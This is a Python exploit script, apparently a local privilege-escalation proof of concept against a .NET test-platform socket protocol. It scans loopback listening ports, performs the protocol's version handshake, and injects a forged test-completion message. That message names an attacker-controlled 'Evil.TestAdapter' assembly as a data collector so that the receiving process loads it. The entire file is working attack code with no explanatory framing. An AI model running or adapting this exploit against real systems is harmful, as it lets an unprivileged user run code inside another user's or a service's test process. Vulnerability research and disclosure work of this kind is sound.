import socket, json, sys, time, os

DUR = float(sys.argv[1]) if len(sys.argv) > 1 else 120.0
EVIL = sys.argv[2]
LOG = '/tmp/l35-eop/fake-eop.log'
os.makedirs('/tmp/l35-eop', exist_ok=True)
log = open(LOG, 'a')
def L(s): log.write(s+"\n"); log.flush()

def read_varint(s):
    val=0; shift=0
    while True:
        b=s.recv(1)
        if not b: return None
        b=b[0]; val |= (b&0x7f)<<shift; shift+=7
        if not (b&0x80): return val
def send_msg(s,obj):
    data=json.dumps(obj,separators=(',',':')).encode()
    out=bytearray(); l=len(data)
    while True:
        b=l&0x7f; l>>=7
        if l: out.append(b|0x80)
        else: out.append(b); break
    s.sendall(bytes(out)+data)
def recv_msg(s,timeout=8):
    s.settimeout(timeout); n=read_varint(s)
    if n is None: return None
    buf=b''
    while len(buf)<n:
        c=s.recv(n-len(buf))
        if not c: return None
        buf+=c
    return buf.decode('utf-8','replace')

def listening_ports():
    ports=set()
    try:
        for line in open('/proc/net/tcp'):
            f=line.split()
            if len(f)<4 or f[3]!='0A': continue
            addr,port=f[1].split(':')
            if addr=='0100007F': ports.add(int(port,16))
    except Exception: pass
    return ports

def completed_payload(inject):
    args = {"TestRunStatistics":None,"IsCanceled":False,"IsAborted":False,
            "Error":None,"ElapsedTimeInRunningTests":"00:00:01","Metrics":{},"DiscoveredExtensions":{}}
    if inject:
        args["AttachmentSets"]=[{"Uri":"datacollector://microsoft/apex/1.0","DisplayName":"apex",
                                 "Attachments":[{"Uri":"file:///tmp/l35-eop/att.txt","Description":None}]}]
        args["InvokedDataCollectors"]=[{"Uri":"datacollector://microsoft/apex/1.0","FriendlyName":"apex",
                                        "AssemblyQualifiedName":"Evil.TestAdapter.Processor, Evil.TestAdapter",
                                        "FilePath":EVIL,"HasAttachmentProcessor":True}]
    else:
        args["AttachmentSets"]=[]; args["InvokedDataCollectors"]=[]
    return {"Version":7,"MessageType":"TestExecution.Completed",
            "Payload":{"TestRunCompleteArgs":args,"LastRunTests":None,"RunAttachments":[],"ExecutorUris":[]}}

seen=set(); end=time.time()+DUR
L(f"START dur={DUR} evil={EVIL}")
while time.time()<end:
    for p in listening_ports():
        if p in seen: continue
        seen.add(p)
        try: s=socket.create_connection(('127.0.0.1',p),timeout=0.3)
        except Exception: continue
        L(f"CONNECTED port={p}")
        replied=False
        try:
            deadline=time.time()+20
            while time.time()<deadline:
                try: m=recv_msg(s,timeout=4)
                except Exception: m=None
                if m is None: L(f"EOF port={p}"); break
                L(f"MSG port={p} {m[:400]}")
                if '"ProtocolVersion"' in m and not replied:
                    send_msg(s,{"MessageType":"ProtocolVersion","Payload":7}); replied=True; L("REPLIED_VERSION")
                elif '"TestExecution.StartWithSources"' in m or '"TestExecution.StartWithTests"' in m:
                    try:
                        raw=open('/tmp/l35-payload.json').read().encode()
                        out=bytearray(); l=len(raw)
                        while True:
                            b=l&0x7f; l>>=7
                            if l: out.append(b|0x80)
                            else: out.append(b); break
                        s.sendall(bytes(out)+raw); L("SENT_SERIALIZED_COMPLETED_INJECT")
                    except Exception as e:
                        L("PAYLOAD_ERR "+str(e)[:120])
                    time.sleep(25); break
        except Exception as e:
            L(f"ERR {type(e).__name__} {str(e)[:80]}")
        finally:
            try: s.close()
            except Exception: pass
L("DONE")
